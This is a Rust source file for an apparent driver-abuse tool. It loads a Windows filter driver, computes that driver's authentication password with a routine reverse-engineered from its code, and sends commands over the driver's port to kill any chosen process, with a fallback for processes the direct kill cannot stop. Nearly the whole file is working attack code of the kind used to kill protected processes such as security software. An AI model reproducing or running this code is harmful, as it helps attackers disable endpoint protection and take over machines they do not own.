// filelock.rs
use crate::filterport::FilterPortClient;
use std::io;
use std::path::Path;

const PORT_NAME: &str = "\\eFileLockPort";

const CMD_START_RELATE: i32 = 0x0A;
const CMD_STOP_RELATE: i32  = 0x0B;
const CMD_KILL_PROCESS: i32 = 0x16;

/// calculate the password needed for StartRelate (reverse-engineered from driver sub_3D720)
fn relate_password(pid: u32) -> u32 {
    let r13 = pid;
    let mut ebp = 0x450e;
    let mut esi = ((r13.wrapping_add(0x450e)) ^ 0xfffff6fd) | 0x56b4;
    esi = esi.wrapping_add(0x1221);
    let mut ebx = r13 & ebp;
    let edi = 0x122u32 << (r13 & 31);
    let r12 = 0x123u32.wrapping_sub(((esi.wrapping_sub(0x50)) & 0x202) | 0xe90f4);
    ebx = (ebx ^ r12) | 0x13bb;
    ebp = ebp.wrapping_sub(ebx);
    let ecx = ebp.wrapping_sub(r13);
    let mut r8 = ebp.wrapping_mul(18);
    let mut edx = (((r8 as i64) * 0x2aaaaaab_i64) >> 32) as i32;
    edx >>= 2;
    edx += ((edx as u32) >> 31) as i32;
    r8 = r8.wrapping_sub((edx as u32).wrapping_mul(24));
    let eax = (ebp.wrapping_add(r13).wrapping_add(0xb9)) & 0x122;
    r8 = ((r8 & 0x110) ^ eax) & esi;
    r8 ^= ebp.wrapping_add(0x119);
    r8 |= (ecx.wrapping_add(0x122)) & (ebp.wrapping_sub(0x1165));
    r8 |= (ebp.wrapping_add(0x1055)) & edi & r12;
    r8
}

#[repr(C, packed)]
struct RelateMsg {
    cmd: i32,
    pad: i32,
    pid: u32,
    password: u32,
}

#[repr(C, packed)]
struct KillMsg {
    cmd: i32,
    pad: i32,
    pid: u32,
}

pub struct FileLockClient {
    inner: FilterPortClient,
}

impl FileLockClient {
    pub fn new(service_name: &str, driver_path: impl AsRef<Path>) -> io::Result<Self> {
        let inner = FilterPortClient::new(service_name, driver_path, "320000", PORT_NAME)?;
        Ok(Self { inner })
    }

    pub fn start_relate(&self) -> io::Result<()> {
        let pid = std::process::id();
        let password = relate_password(pid);

        let msg = RelateMsg {
            cmd: CMD_START_RELATE,
            pad: 0,
            pid,
            password,
        };

        let bytes = unsafe {
            std::slice::from_raw_parts(
                &msg as *const _ as *const u8,
                std::mem::size_of::<RelateMsg>(),
            )
        };

        self.inner.send_raw(bytes)?;
        println!(
            "[+] StartRelate success (pid={}, password=0x{:x})",
            pid, password
        );
        Ok(())
    }

    pub fn stop_relate(&self) -> io::Result<()> {
        let msg = RelateMsg {
            cmd: CMD_STOP_RELATE,
            pad: 0,
            pid: 0,
            password: 0,
        };

        let bytes = unsafe {
            std::slice::from_raw_parts(
                &msg as *const _ as *const u8,
                std::mem::size_of::<RelateMsg>(),
            )
        };

        self.inner.send_raw(bytes)?;
        println!("[+] StopRelate success");
        Ok(())
    }

    pub fn kill_process(&self, target_pid: u32) -> io::Result<()> {
        // try direct kill first
        if self.kill_process_raw(target_pid).is_ok() {
            println!("[+] Process {} terminated (direct)", target_pid);
            return Ok(());
        }

        // if direct kill fails, try StartRelate
        println!("[*] Direct kill failed, trying StartRelate...");
        self.start_relate()?;

        let result = self.kill_process_raw(target_pid);
        let _ = self.stop_relate();

        result?;
        println!("[+] Process {} terminated (via relate)", target_pid);
        Ok(())
    }

    fn kill_process_raw(&self, target_pid: u32) -> io::Result<()> {
        let msg = KillMsg {
            cmd: CMD_KILL_PROCESS,
            pad: 0,
            pid: target_pid,
        };

        let bytes = unsafe {
            std::slice::from_raw_parts(
                &msg as *const _ as *const u8,
                std::mem::size_of::<KillMsg>(),
            )
        };

        self.inner.send_raw(bytes).map_err(io::Error::from)
    }

    #[allow(dead_code)]
    pub fn uninstall(&mut self) -> io::Result<()> {
        self.inner.uninstall().map_err(io::Error::from)
    }
}